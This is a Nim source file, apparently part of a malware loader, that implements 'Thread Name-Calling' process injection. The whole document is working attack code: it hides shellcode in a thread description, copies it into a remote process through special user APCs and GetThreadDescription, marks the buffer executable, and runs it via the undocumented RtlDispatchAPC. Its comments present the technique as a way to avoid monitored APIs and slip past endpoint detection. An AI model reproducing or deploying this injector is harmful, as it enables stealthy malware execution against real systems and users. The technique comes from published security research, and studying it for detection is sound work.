#═══════════════════════════════════════════════════════════════
# THREAD NAME-CALLING INJECTION (hasherezade / Check Point Research)
#═══════════════════════════════════════════════════════════════
# Abuses GetThreadDescription/SetThreadDescription APIs to inject
# shellcode into a remote process without VirtualAllocEx or
# WriteProcessMemory.
#
# How it works:
#  1. Spawn target process suspended, then resume + wait for init
#  2. NtSetInformationThread(ThreadNameInformation=38) — kernel
#     stores shellcode as "thread name" in non-paged pool
#  3. Queue APC: GetThreadDescription(NtCurrentThread, &PEB+0x340)
#     — remote process allocates heap buffer, copies shellcode
#     from kernel pool into its own user-mode memory, writes
#     pointer to PEB.SpareUlongs
#  4. Poll PEB+0x340 via ReadProcessMemory for the buffer pointer
#  5. VirtualProtectEx → change buffer from RW to RX
#  6. Queue APC: RtlDispatchAPC(shellcodePtr, 0, -1) — executes
#
# Why this is stealthy:
#  - No VirtualAllocEx / WriteProcessMemory / NtWriteVirtualMemory
#  - Remote allocation done by GetThreadDescription (heap alloc)
#  - Write primitive is NtSetInformationThread (thread naming API)
#  - Execution via RtlDispatchAPC (undocumented, ordinal-only)
#  - NtQueueApcThreadEx2 Special User APCs fire on any thread
#  - Very few EDRs monitor ThreadNameInformation for injection
#
# Requires: Windows 10 build 19045+ (for NtQueueApcThreadEx2)
# Reference: https://research.checkpoint.com/2024/thread-name-calling/
#            https://github.com/hasherezade/thread_namecalling
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_THREAD_NAME_CALLING:

    const
      TncThreadNameInformation = 38'u32
      TncSpecialUserApc = 1'u32  # QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC
      TncPebSpareOffset = 0x340'u64  # PEB.SpareUlongs — unused field

    type
      TncUnicodeStr = object
        Length: uint16
        MaximumLength: uint16
        Buffer: pointer

      # PROCESS_BASIC_INFORMATION for PEB address retrieval
      TncProcessBasicInfo = object
        ExitStatus: int32
        PebBaseAddress: pointer
        AffinityMask: uint
        BasePriority: int32
        UniqueProcessId: uint
        InheritedFromUniqueProcessId: uint

      # NtQueueApcThreadEx2 — Special User APCs (Win10 19045+)
      TncQueueApcEx2Proc = proc(
        ThreadHandle: HANDLE,
        ReserveHandle: HANDLE,
        ApcFlags: ULONG,
        ApcRoutine: PVOID,
        ApcArgument1: PVOID,
        ApcArgument2: PVOID,
        ApcArgument3: PVOID
      ): NTSTATUS {.stdcall.}

      # NtQueryInformationProcess for PEB address
      TncQueryProcessProc = proc(
        ProcessHandle: HANDLE,
        ProcessInformationClass: ULONG,
        ProcessInformation: PVOID,
        ProcessInformationLength: ULONG,
        ReturnLength: ptr ULONG
      ): NTSTATUS {.stdcall.}

    proc threadNameCallingInject(hProcess: HANDLE, hThread: HANDLE, shellcode: openArray[byte]): bool =
      ## Thread Name-Calling injection — two-APC approach
      ## 1) Resume suspended process so kernelbase.dll initializes
      ## 2) NtSetInformationThread writes shellcode to kernel pool as thread name
      ## 3) GetThreadDescription APC copies to remote heap
      ## 4) RtlDispatchAPC APC executes it

      let hNtdll = GetModuleHandleA("ntdll.dll")
      let hKernelbase = GetModuleHandleA("kernelbase.dll")

      # === Resolve required APIs ===

      let pQueueApcEx2 = cast[TncQueueApcEx2Proc](GetProcAddress(hNtdll, "NtQueueApcThreadEx2"))
      if pQueueApcEx2 == nil:
        when defined(VERBOSE):
          echo "[!] NtQueueApcThreadEx2 not found (requires Win10 build 19045+)"
        return false

      let pGetThreadDesc = cast[PVOID](GetProcAddress(hKernelbase, "GetThreadDescription"))
      if pGetThreadDesc == nil:
        when defined(VERBOSE):
          echo "[!] GetThreadDescription not found in kernelbase.dll"
        return false

      # RtlDispatchAPC — undocumented execution proxy (ntdll ordinal 8)
      let pRtlDispatchAPC = cast[PVOID](GetProcAddress(hNtdll, cast[LPCSTR](cast[uint](8))))
      if pRtlDispatchAPC == nil:
        when defined(VERBOSE):
          echo "[!] RtlDispatchAPC (ordinal 8) not found in ntdll"
        return false

      when defined(VERBOSE):
        echo "[+] Resolved: NtQueueApcThreadEx2, GetThreadDescription, RtlDispatchAPC"

      # === Step 1: Resume thread so the process initializes ===
      # GetThreadDescription lives in kernelbase.dll — the process must finish
      # LdrInitializeThunk before we can call it via APC.
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let resumeStatus = NtResumeThread(hThread, nil)
        if resumeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtResumeThread failed: {resumeStatus:#x}"
          return false
      else:
        if ResumeThread(hThread) == cast[DWORD](-1):
          when defined(VERBOSE):
            echo &"[!] ResumeThread failed: {GetLastError()}"
          return false

      # Wait for process initialization (loader, DLLs, CRT)
      Sleep(2000)

      when defined(VERBOSE):
        echo "[+] Process resumed and initialized"

      # === Step 2: Get remote PEB address ===
      let pQueryProcess = cast[TncQueryProcessProc](GetProcAddress(hNtdll, "NtQueryInformationProcess"))
      if pQueryProcess == nil:
        when defined(VERBOSE):
          echo "[!] Failed to resolve NtQueryInformationProcess"
        return false

      var pbi: TncProcessBasicInfo
      var retLen: ULONG
      let pbiStatus = pQueryProcess(hProcess, cast[ULONG](0), cast[PVOID](addr pbi), cast[ULONG](sizeof(TncProcessBasicInfo)), addr retLen)
      if pbiStatus != 0:
        when defined(VERBOSE):
          echo &"[!] NtQueryInformationProcess failed: {pbiStatus:#x}"
        return false

      let pebAddr = cast[uint64](pbi.PebBaseAddress)
      let remotePtr = cast[PVOID](pebAddr + TncPebSpareOffset)

      when defined(VERBOSE):
        echo &"[*] Remote PEB: {pebAddr:#x}, output ptr: {cast[uint64](remotePtr):#x} (PEB+0x340)"

      # === Step 3: Set thread name to shellcode via NtSetInformationThread ===
      # Kernel stores this in ETHREAD.ThreadName (non-paged pool)
      var nameStr: TncUnicodeStr
      nameStr.Length = cast[uint16](shellcode.len)
      nameStr.MaximumLength = cast[uint16](shellcode.len)
      nameStr.Buffer = unsafeAddr shellcode[0]

      when defined(VERBOSE):
        echo &"[*] Setting thread name ({shellcode.len} bytes of shellcode)"

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let setStatus = NtSetInformationThread(
          hThread,
          cast[ULONG](TncThreadNameInformation),
          cast[PVOID](addr nameStr),
          cast[ULONG](sizeof(TncUnicodeStr))
        )
        if setStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtSetInformationThread failed: {setStatus:#x}"
          return false
      else:
        type TncSetInfoProc = proc(th: HANDLE, tic: ULONG, ti: PVOID, til: ULONG): NTSTATUS {.stdcall.}
        let pSetInfo = cast[TncSetInfoProc](GetProcAddress(hNtdll, "NtSetInformationThread"))
        if pSetInfo == nil:
          when defined(VERBOSE):
            echo "[!] Failed to resolve NtSetInformationThread"
          return false
        let setStatus = pSetInfo(hThread, cast[ULONG](TncThreadNameInformation), cast[PVOID](addr nameStr), cast[ULONG](sizeof(TncUnicodeStr)))
        if setStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtSetInformationThread failed: {setStatus:#x}"
          return false

      when defined(VERBOSE):
        echo "[+] Thread name set (shellcode stored in kernel pool)"

      # === Step 4: Queue APC #1 — GetThreadDescription ===
      # When this fires in the remote process:
      #   GetThreadDescription(NtCurrentThread(), &PEB.SpareUlongs)
      # → allocates heap buffer in remote process
      # → copies thread name (shellcode) from kernel pool to heap
      # → writes buffer pointer to PEB+0x340
      let ntCurrentThread = cast[PVOID](cast[uint](not 1'u))  # (HANDLE)(-2) pseudo-handle

      let apc1Status = pQueueApcEx2(
        hThread,
        cast[HANDLE](0),                  # no reserve
        cast[ULONG](TncSpecialUserApc),   # fires on any thread (non-alertable OK)
        pGetThreadDesc,                    # APC routine: GetThreadDescription
        ntCurrentThread,                   # arg1: NtCurrentThread() → this thread
        remotePtr,                         # arg2: output pointer location (PEB+0x340)
        cast[PVOID](0)                     # arg3: unused
      )
      if apc1Status != 0:
        when defined(VERBOSE):
          echo &"[!] APC #1 (GetThreadDescription) queue failed: {apc1Status:#x}"
        return false

      when defined(VERBOSE):
        echo "[+] APC #1 queued: GetThreadDescription(NtCurrentThread, PEB+0x340)"

      # === Step 5: Poll PEB+0x340 for the shellcode buffer pointer ===
      # GetThreadDescription writes the allocated PWSTR pointer here
      # Special User APC fires at next kernel-to-user transition
      var shellcodeAddr: PVOID = nil
      var bytesRead: SIZE_T

      for attempt in 0..<100:  # up to 10 seconds
        if ReadProcessMemory(hProcess, remotePtr, addr shellcodeAddr, cast[SIZE_T](sizeof(pointer)), addr bytesRead) != 0:
          if shellcodeAddr != nil:
            break
        Sleep(100)

      if shellcodeAddr == nil:
        when defined(VERBOSE):
          echo "[!] Timed out waiting for remote buffer pointer at PEB+0x340"
        return false

      when defined(VERBOSE):
        echo &"[+] Remote shellcode buffer: {cast[uint64](shellcodeAddr):#x} (heap allocation)"

      # === Step 6: Change protection from RW to RX ===
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var baseAddr: PVOID = shellcodeAddr
        var regionSize: SIZE_T = cast[SIZE_T](shellcode.len)
        var oldProtect: ULONG
        let protStatus = NtProtectVirtualMemory(
          hProcess,
          addr baseAddr,
          addr regionSize,
          PAGE_EXECUTE_READ,
          addr oldProtect
        )
        if protStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtProtectVirtualMemory failed: {protStatus:#x}"
          return false
      else:
        var oldProtect: DWORD
        if VirtualProtectEx(hProcess, shellcodeAddr, shellcode.len, PAGE_EXECUTE_READ, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtectEx failed: {GetLastError()}"
          return false

      when defined(VERBOSE):
        echo "[+] Buffer protection changed to RX"

      # === Step 7: Queue APC #2 — execute via RtlDispatchAPC ===
      # RtlDispatchAPC(NormalRoutine, NormalContext, SystemArgument1)
      # → calls NormalRoutine(NormalContext)
      # → SystemArgument1 = (void*)(-1) skips activation context
      let apc2Status = pQueueApcEx2(
        hThread,
        cast[HANDLE](0),                  # no reserve
        cast[ULONG](TncSpecialUserApc),   # fires on any thread
        pRtlDispatchAPC,                  # APC routine: RtlDispatchAPC
        shellcodeAddr,                    # arg1: shellcode address (NormalRoutine)
        cast[PVOID](0),                   # arg2: 0 (NormalContext)
        cast[PVOID](cast[uint](not 0'u))  # arg3: (void*)(-1) skip activation ctx
      )
      if apc2Status != 0:
        when defined(VERBOSE):
          echo &"[!] APC #2 (RtlDispatchAPC) queue failed: {apc2Status:#x}"
        return false

      when defined(VERBOSE):
        echo "[+] APC #2 queued: RtlDispatchAPC → shellcode execution"
        echo "[+] Thread Name-Calling injection complete"

      return true
